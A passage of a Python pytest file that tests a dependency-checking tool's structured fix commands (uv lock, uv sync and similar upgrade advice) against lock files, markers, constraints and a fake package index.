        ("conda-env", "environment.yml", None),
        ("pipfile", "Pipfile.lock", None),
        ("pixi", "pixi.lock", None),
    ],
)
def test_structured_fix_commands_per_input(tmp_path, kind, filename, argv):
    path = tmp_path / filename
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    source = Source(filename, kind=kind, path=path, uv_pyproject=tmp_path / "pyproject.toml" if kind == "uv" else None)
    cell = fix.Cell(Row(Package("x", "1"), {target: Status.SOURCE}), target, source, fix.UPGRADE, "2")
    (step,) = fix.commands_json([cell], False)
    assert step["advice"] == " ".join(fix.how(source, [cell]))
    assert step["expect"] == [{"package": "x", "at_least": "2", "targets": ["win-arm64"]}]
    assert step["packages"] == ["x"] and step["targets"] == ["win-arm64"]
    if argv is None:
        assert "command" not in step and step["reason"]
    else:
        assert step["command"] == argv
        assert step["cwd"] == str(tmp_path)
        assert step["edits"] == []
        assert step["then"] == ([["uv", "sync"]] if kind == "uv" else [])
    assert fix.commands_json([fix.Cell(cell.row, target, source, fix.NONE)], False) == []


def test_structured_fix_commands_uv_script(tmp_path):
    script = tmp_path / "a script.py"
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    source = Source("a script.py.lock", kind="uv", path=script.with_suffix(".py.lock"), uv_script=str(script))
    cell = fix.Cell(Row(Package("x", "1"), {target: Status.SOURCE}), target, source, fix.UPGRADE, "2")
    (step,) = fix.commands_json([cell], False)
    assert step["command"] == ["uv", "lock", "--script", str(script), "--upgrade-package", "x"]
    assert step["then"] == []


def test_structured_fix_commands_cli(capsys, fake_pypi, gap_wheels, tmp_path):
    reqs = _fixme_requirements(tmp_path)
    args = [reqs, "-p", "3.14t", "-t", "win-arm64"]
    _, plain, _ = gap_wheels_json(capsys, *args)
    _, fixed, _ = gap_wheels_json(capsys, *args, "--fix")
    assert "fix_commands" not in plain
    (step,) = fixed["fix_commands"]
    assert step["expect"] == [{"package": "fixme", "at_least": "1.3", "targets": ["win-arm64"]}]
    assert "command" not in step and step["reason"]


@pytest.mark.parametrize(
    "header",
    [
        _UV_EXPORT.format(command="uv export -o requirements.txt"),
        _UV_EXPORT.format(command='uv export --project "my app" -o requirements.txt'),
        "# This file is @generated by PDM.\n",
        "# This file is autogenerated by pip-compile with Python 3.12\n",
    ],
)
def test_structured_fix_commands_export_advice(capsys, fake_pypi, gap_wheels, tmp_path, header):
    reqs = _fixme_requirements(tmp_path, header + _HASHED_FIXME)
    _, data, _ = gap_wheels_json(capsys, reqs, "-p", "3.14t", "-t", "win-arm64", "--fix")
    (step,) = data["fix_commands"]
    assert "command" not in step and "cwd" not in step
    assert step["reason"] and "pins hashes" in step["advice"]


def test_structured_fix_commands_split_versions(tmp_path):
    targets = build_targets(["3.14t"], ["win-arm64", "win-amd64"])
    row = Row(Package("x", "1"), dict.fromkeys(targets, Status.SOURCE))
    source = Source("poetry.lock", kind="poetry", path=tmp_path / "poetry.lock")
    cells = [
        fix.Cell(row, target, source, fix.UPGRADE, version) for target, version in zip(targets, ["2", "3"], strict=True)
    ]
    (step,) = fix.commands_json(cells, False)
    assert "command" not in step and step["reason"]
    assert step["expect"] == [
        {"package": "x", "at_least": "2", "targets": [targets[0].label(False)]},
        {"package": "x", "at_least": "3", "targets": [targets[1].label(False)]},
    ]


def _uv_cell(tmp_path, name="uv.lock", cutoff=None, **source):
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    source = Source(name, kind="uv", path=tmp_path / name, uv_pyproject=tmp_path / "pyproject.toml", **source)
    return fix.Cell(Row(Package("x", "1"), {target: Status.SOURCE}), target, source, fix.UPGRADE, "2", cutoff=cutoff)


def test_structured_fix_commands_uv_split_versions(tmp_path):
    """uv locks one release of x for every target: no one uv lock --upgrade-package reaches 2 here and 3 there."""
    targets = build_targets(["3.14t"], ["win-arm64", "linux-x86_64"])
    row = Row(Package("x", "1"), dict.fromkeys(targets, Status.SOURCE))
    source = Source("uv.lock", kind="uv", path=tmp_path / "uv.lock", uv_pyproject=tmp_path / "pyproject.toml")
    cells = [
        fix.Cell(row, target, source, fix.UPGRADE, version) for target, version in zip(targets, ["2", "3"], strict=True)
    ]
    (step,) = fix.commands_json(cells, False)
    assert "command" not in step and "cwd" not in step and "then" not in step
    assert step["reason"] == step["advice"]
    assert step["reason"].startswith("No one release of x has wheels for all of these targets (")
    assert step["reason"].endswith("): pick the one for the targets you need.")
    assert [e["at_least"] for e in step["expect"]] == ["2", "3"]


def test_structured_fix_commands_uv_override(tmp_path):
    """uv lock can't move past a [manifest] override of the package: no command, though the text names one."""
    overrides = {"overrides": [{"name": "X", "specifier": "<2"}]}
    cell = _uv_cell(tmp_path, uv_manifest=overrides)
    (step,) = fix.commands_json([cell], False)
    assert "command" not in step and "override" in step["reason"]
    assert step["advice"] == " ".join(fix.how(cell.source, [cell]))
    # Another package's override leaves x's command.
    (step,) = fix.commands_json([_uv_cell(tmp_path, uv_manifest={"overrides": [{"name": "y"}]})], False)
    assert step["command"] == ["uv", "lock", "--upgrade-package", "x"]


def test_structured_fix_commands_uv_lock_named_otherwise(tmp_path):
    """uv lock in the folder updates uv.lock, not uv-linux.lock."""
    cell = _uv_cell(tmp_path, "uv-linux.lock")
    (step,) = fix.commands_json([cell], False)
    assert "command" not in step and "uv-linux.lock" in step["reason"]
    assert step["advice"] == " ".join(fix.how(cell.source, [cell]))


def test_structured_fix_commands_uv_cutoff(tmp_path):
    """A release uploaded after uv's exclude-newer: the cutoff must move first, so there's no command."""
    cell = _uv_cell(tmp_path, cutoff=(datetime(2025, 1, 1, tzinfo=UTC), datetime(2025, 6, 1, tzinfo=UTC)))
    (step,) = fix.commands_json([cell], False)
    assert "command" not in step and step["reason"]
    assert step["advice"] == " ".join(fix.how(cell.source, [cell]))
    assert step["advice"].startswith("First move uv's exclude-newer")


def test_structured_fix_commands_constraint_relax(tmp_path):
    """A -c constraint that leaves the release out must be relaxed first: no command."""
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    source = Source(
        "requirements.txt", kind="requirements", path=tmp_path / "requirements.txt", constraint_specs={"x": {"<2"}}
    )
    cell = fix.Cell(Row(Package("x", "1"), {target: Status.SOURCE}), target, source, fix.UPGRADE, "2")
    (step,) = fix.commands_json([cell], False)
    assert "command" not in step
    assert step["reason"] == "The cutoff or a constraint must be changed before an exact command can be given."
    assert step["advice"].startswith("Relax x<2 in the -c constraints of requirements.txt")


def test_structured_fix_commands_refuse_two_edits_of_one_requirement(tmp_path, monkeypatch):
    """One requirement that needs a different edit on each target has no one edit to make: no command."""
    targets = build_targets(["3.14t"], ["win-arm64", "linux-x86_64"])
    source = Source("uv.lock", kind="uv", path=tmp_path / "uv.lock", uv_pyproject=tmp_path / "pyproject.toml")
    cells = [
        fix.Cell(Row(Package("x", pinned), {target: Status.SOURCE}), target, source, fix.UPGRADE, version)
        for target, pinned, version in zip(targets, ["1", "1.5"], ["2", "3"], strict=True)
    ]
    pyproject = str(tmp_path / "pyproject.toml")
    monkeypatch.setattr(fix, "edits", lambda c: (fix.Edit(pyproject, "x<2", f"x>={c.version}"),))
    (step,) = fix.commands_json(cells, False)
    assert "command" not in step
    assert step["reason"] == "The same requirement needs different edits on different targets."
    assert step["edits"] == []
    # One edit for both: the command, with it.
    monkeypatch.setattr(fix, "edits", lambda c: (fix.Edit(pyproject, "x<2", "x>=3"),))
    (step,) = fix.commands_json(cells, False)
    assert step["command"] == ["uv", "lock"] and step["then"] == [["uv", "sync"]]
    assert step["edits"] == [{"file": pyproject, "from": "x<2", "to": "x>=3", "script": False}]


@pytest.mark.parametrize(
    "marker,held",
    [
        # uv 0.13.1 drops a requirement under an extra nothing asks for, and one whose marker can't hold for the lock's
        # Pythons, and picks parentpkg 3.0 (which pins childpkg==1.0): wheelgap can't tell such a bound apart, so the
        # hold stays rather than apply <3 and pick 2.0
        ("extra == 'foo'", True),
        ("python_version < '3.10'", True),
        ("python_full_version < '3.13.1'", True),  # holds for 3.13.0, not a later patch release
        ("sys_platform == 'win32' or python_version < '3.10'", False),  # the platform part is applied, as below
        # one that holds for every Python the lock covers, or only narrows the platform, is applied: uv picks 2.0
        ("python_version >= '3.10'", False),
        ("sys_platform == 'linux'", False),
        ("sys_platform == 'linux' and python_full_version >= '3.10'", False),
    ],
)
def test_fix_uv_lock_held_back_parent_bound_under_a_marker(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, marker, held
):
    # #687: capper requires parentpkg, and parentpkg<3 under a marker. Checked with uv 0.13.1 on the same releases.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    meta.files["parentpkg-3.0-py3-none-any.whl.metadata"] = metadata("childpkg==1.0", version="3.0")
    releases = {
        "1.0": [on_pypi(PARENT_WHEEL)],
        "2.0": [on_pypi(PARENT_NEW_WHEEL)],
        "3.0": [on_pypi("parentpkg-3.0-py3-none-any.whl")],
    }
    parent_on_pypi(monkeypatch, meta, releases=releases)
    capper = (
        '\n[[package]]\nname = "capper"\nversion = "0.1.0"\nsource = { directory = "libs/capper" }\n'
        'dependencies = [{ name = "parentpkg" }]\n\n[package.metadata]\nrequires-dist = [\n'
        '    { name = "parentpkg" },\n'
        f'    {{ name = "parentpkg", specifier = "<3", marker = "{marker}" }},\n]\n'
    )
    lock = held_lock(app_deps='[{ name = "capper" }, { name = "parentpkg" }]', app_requires=None, tail=capper)
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("uv lock --upgrade-package childpkg --upgrade-package parentpkg" in out) is not held


@pytest.mark.parametrize("marker,held", [("extra == 'foo'", True), ("python_version < '3.10'", True), (None, False)])
def test_fix_uv_lock_held_back_parent_project_bound_under_a_marker(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, marker, held
):
    # #687: the project's own bound on parentpkg under an extra or a Python marker is just as unsure.
    monkeypatch.setitem(FAKE_INDEX, "childpkg", CHILD_RELEASES)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    meta.files["parentpkg-3.0-py3-none-any.whl.metadata"] = metadata("childpkg==1.0", version="3.0")
    releases = {
        "1.0": [on_pypi(PARENT_WHEEL)],
        "2.0": [on_pypi(PARENT_NEW_WHEEL)],
        "3.0": [on_pypi("parentpkg-3.0-py3-none-any.whl")],
    }
    parent_on_pypi(monkeypatch, meta, releases=releases)
    where = "" if marker is None else f', marker = "{marker}"'
    app_requires = f'[{{ name = "parentpkg" }}, {{ name = "parentpkg", specifier = "<3"{where} }}]'
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=app_requires), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("--upgrade-package parentpkg" in out) is not held


def _child_wheels(version, *platforms):
    return [f"childpkg-{version}-cp313-cp313-{p}.whl" for p in platforms] + [f"childpkg-{version}.tar.gz"]


@pytest.mark.parametrize(
    "requires,landing",
    [
        # pydantic-style: parentpkg 2.0 pins childpkg==3.0, past the nearest release with the wheel (2.0): uv lands on
        # 3.0, so that's the release the advice names
        (("childpkg==3.0",), "3.0"),
        # a range: uv takes the newest release it allows
        (("childpkg>=1",), "3.0"),
        (("childpkg>=1,<2.5",), "2.0"),
        # pinned to a release without the wheel, or a range whose newest release has none: the hold stays
        (("childpkg==2.5",), None),
        (("childpkg>=1,<2.9",), None),
    ],
)
def test_fix_uv_lock_held_back_parent_lands_where_its_requirement_takes_it(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, requires, landing
):
    # #914: childpkg 2.0 and 3.0 have the win-arm64 wheel, 2.5 has only an sdist. The release the upgrade claims is
    # the one uv lands on under parentpkg 2.0's requirement, not the nearest one with the wheel.
    releases = {
        "1.0": ["childpkg-1.0.tar.gz"],
        "2.0": _child_wheels("2.0", "win_arm64"),
        "2.5": ["childpkg-2.5.tar.gz"],
        "3.0": _child_wheels("3.0", "win_arm64"),
    }
    monkeypatch.setitem(FAKE_INDEX, "childpkg", releases)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta, *requires)
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None), encoding="utf-8")
    args = (str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    _, out, _ = run(capsys, *args)
    held = landing is None
    assert ("rules out the newer release with a wheel for win-arm64 (its 2.0 has the wheel" in out) is held
    assert ("uv lock --upgrade-package childpkg --upgrade-package parentpkg" in out) is not held
    if held:
        return
    assert (
        f"childpkg 1.0 -> {landing}: win-arm64 (parentpkg requires childpkg==1.0, so upgrade parentpkg with it)" in out
    )
    assert f"so check that it's at least childpkg=={landing}, then run wheelgap again" in out
    _, data, _ = gap_wheels_json(capsys, *args)
    cell = next(p for p in data["packages"] if p["name"] == "childpkg")["fix"]["win-arm64"]
    assert cell["kind"] == "upgrade" and cell["version"] == landing
    (step,) = data["fix_commands"]
    assert step["expect"] == [{"package": "childpkg", "at_least": landing, "targets": ["win-arm64"]}]


def test_fix_uv_lock_held_back_parent_landing_bounded_by_the_project(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch
):
    # #914: parentpkg 2.0 allows any childpkg, but the project caps it <3: uv lands on 2.0.
    releases = {
        "1.0": ["childpkg-1.0.tar.gz"],
        "2.0": _child_wheels("2.0", "win_arm64"),
        "3.0": ["childpkg-3.0.tar.gz"],
    }
    monkeypatch.setitem(FAKE_INDEX, "childpkg", releases)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta, "childpkg>=1")
    app_requires = '[{ name = "parentpkg" }, { name = "childpkg", specifier = "<3" }]'
    lock = held_lock(app_deps='[{ name = "childpkg" }, { name = "parentpkg" }]', app_requires=app_requires)
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert "childpkg 1.0 -> 2.0: win-arm64" in out
    assert "so check that it's at least childpkg==2.0" in out


@pytest.mark.parametrize("pin,held", [("childpkg==3.0", True), ("childpkg==2.0", False)])
def test_fix_uv_lock_held_back_parent_landing_loses_a_wheel(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, pin, held
):
    # #914: locked childpkg 1.0 has a musl wheel; parentpkg 2.0 pins 3.0, which has none: upgrading would trade the
    # win-arm64 gap for one on musl-x86_64, so the hold stays.
    releases = {
        "1.0": _child_wheels("1.0", "musllinux_1_2_x86_64"),
        "2.0": _child_wheels("2.0", "win_arm64", "musllinux_1_2_x86_64"),
        "3.0": _child_wheels("3.0", "win_arm64"),
    }
    monkeypatch.setitem(FAKE_INDEX, "childpkg", releases)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    musl = f'wheels = [{{ url = "{PYPI_FILES}/childpkg-1.0-cp313-cp313-musllinux_1_2_x86_64.whl" }}]\n'
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None, tail=musl), encoding="utf-8")
    parent_on_pypi(monkeypatch, meta, pin)
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64,musl-x86_64", "--fix")
    assert (HELD_WIN in out) is held
    assert ("--upgrade-package parentpkg" in out) is not held


@pytest.mark.parametrize(
    "releases,landing",
    [
        # childpkg 2.0 needs otherpkg>=2, but the project pins otherpkg==1.0 and the command doesn't move it: uv takes
        # the newest release that doesn't need it, 1.5
        ({"1.5": _child_wheels("1.5", "win_arm64"), "2.0": _child_wheels("2.0", "win_arm64")}, "1.5"),
        # ... which has no wheel: the hold stays
        ({"1.5": ["childpkg-1.5.tar.gz"], "2.0": _child_wheels("2.0", "win_arm64")}, None),
    ],
)
def test_fix_uv_lock_held_back_parent_landing_steps_down_past_its_own_requirements(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, releases, landing
):
    monkeypatch.setitem(FAKE_INDEX, "childpkg", {"1.0": ["childpkg-1.0.tar.gz"], **releases})
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    meta.files["childpkg-2.0-cp313-cp313-win_arm64.whl.metadata"] = metadata(
        "otherpkg>=2", name="childpkg", version="2.0"
    )
    parent_on_pypi(monkeypatch, meta, "childpkg>=1")
    otherpkg = (
        '\n[[package]]\nname = "otherpkg"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        f'wheels = [{{ url = "{PYPI_FILES}/otherpkg-1.0-py3-none-any.whl" }}]\n'
    )
    lock = held_lock(
        app_deps='[{ name = "otherpkg" }, { name = "parentpkg" }]',
        app_requires='[{ name = "otherpkg", specifier = "==1.0" }, { name = "parentpkg" }]',
        tail=otherpkg,
    )
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert "childpkg 1.0 -> 2.0" not in out
    assert (HELD_WIN in out) is (landing is None)
    if landing is not None:
        assert f"childpkg 1.0 -> {landing}: win-arm64" in out
        assert f"so check that it's at least childpkg=={landing}" in out


def test_fix_uv_lock_held_back_parent_landing_never_a_downgrade(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch
):
    # #914: parentpkg 2.0 requires childpkg<1.0, and 0.9 has the wheel: that's a downgrade, not an upgrade.
    releases = {"0.9": _child_wheels("0.9", "win_arm64"), "1.0": ["childpkg-1.0.tar.gz"], **CHILD_RELEASES}
    monkeypatch.setitem(FAKE_INDEX, "childpkg", releases)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    parent_on_pypi(monkeypatch, meta, "childpkg<1.0")
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert "childpkg 1.0 -> 0.9" not in out
    assert HELD_WIN in out


@pytest.mark.parametrize(
    "newest,landing",
    [
        # qpkg (from PyPI) is locked requiring childpkg<3. uv may move qpkg too, so both picks must pass: 2.0 with its
        # bound, 3.0 without; the lower is named
        (_child_wheels("3.0", "win_arm64"), "2.0"),
        (["childpkg-3.0.tar.gz"], None),  # without the bound uv may land on 3.0, which has no wheel
    ],
)
def test_fix_uv_lock_held_back_parent_landing_with_and_without_a_registry_dependents_bound(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, newest, landing
):
    releases = {"1.0": ["childpkg-1.0.tar.gz"], "2.0": _child_wheels("2.0", "win_arm64"), "3.0": newest}
    monkeypatch.setitem(FAKE_INDEX, "childpkg", releases)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata("childpkg==1.0")
    meta.files["qpkg-1.0-py3-none-any.whl.metadata"] = metadata("childpkg<3", name="qpkg")
    parent_on_pypi(monkeypatch, meta, "childpkg>=1")
    qpkg = (
        '\n[[package]]\nname = "qpkg"\nversion = "1.0"\nsource = { registry = "https://pypi.org/simple" }\n'
        'dependencies = [{ name = "childpkg" }]\n'
        f'wheels = [{{ url = "{PYPI_FILES}/qpkg-1.0-py3-none-any.whl" }}]\n'
    )
    lock = held_lock(app_deps='[{ name = "parentpkg" }, { name = "qpkg" }]', app_requires=None, tail=qpkg)
    (tmp_path / "uv.lock").write_text(lock, encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.13", "-t", "win-arm64", "--fix")
    assert (HELD_WIN in out) is (landing is None)
    if landing is not None:
        assert f"childpkg 1.0 -> {landing}: win-arm64" in out
        assert f"so check that it's at least childpkg=={landing}" in out


@pytest.mark.parametrize("newest_has_313", [True, False])
def test_fix_uv_lock_held_back_on_one_python_lands_for_all(
    capsys, fake_pypi, meta, gap_wheels, tmp_path, monkeypatch, newest_has_313
):
    # #914: parentpkg 1.0 pins childpkg==1.0 on Python 3.14 only. On 3.13 the nearest release with the wheel is 2.0; on
    # 3.14 the upgrade goes through parentpkg 2.0, which lands childpkg on 3.0. uv upgrades childpkg once for both, so
    # when 3.0 has the 3.13 wheel both cells name 3.0 in one command; when it hasn't, the 3.14 cell stays held.
    tags = ("cp313-cp313-win_arm64", "cp314-cp314-win_arm64") if newest_has_313 else ("cp314-cp314-win_arm64",)
    releases = {
        "1.0": ["childpkg-1.0.tar.gz"],
        "2.0": ["childpkg-2.0-cp313-cp313-win_arm64.whl", "childpkg-2.0.tar.gz"],
        "3.0": [f"childpkg-3.0-{t}.whl" for t in tags] + ["childpkg-3.0.tar.gz"],
    }
    monkeypatch.setitem(FAKE_INDEX, "childpkg", releases)
    meta.files[PARENT_WHEEL + ".metadata"] = metadata('childpkg==1.0; python_version >= "3.14"')
    parent_on_pypi(monkeypatch, meta, "childpkg>=1")
    (tmp_path / "uv.lock").write_text(held_lock(app_requires=None), encoding="utf-8")
    args = (str(tmp_path / "uv.lock"), "-p", "3.13", "-p", "3.14", "-t", "win-arm64", "--fix")
    _, out, _ = run(capsys, *args)
    assert "No one release" not in out
    _, data, _ = gap_wheels_json(capsys, *args)
    fixes = next(p for p in data["packages"] if p["name"] == "childpkg")["fix"]
    (step,) = data["fix_commands"]
    if newest_has_313:
        assert fixes["3.13 win-arm64"]["version"] == fixes["3.14 win-arm64"]["version"] == "3.0"
        assert step["command"] == ["uv", "lock", "--upgrade-package", "childpkg", "--upgrade-package", "parentpkg"]
        assert step["expect"] == [
            {"package": "childpkg", "at_least": "3.0", "targets": ["3.13 win-arm64", "3.14 win-arm64"]}
        ]
    else:
        assert fixes["3.13 win-arm64"]["version"] == "2.0"
        assert fixes["3.14 win-arm64"]["kind"] == "none" and fixes["3.14 win-arm64"]["reason"] == "held_back"
        assert step["command"] == ["uv", "lock", "--upgrade-package", "childpkg"]
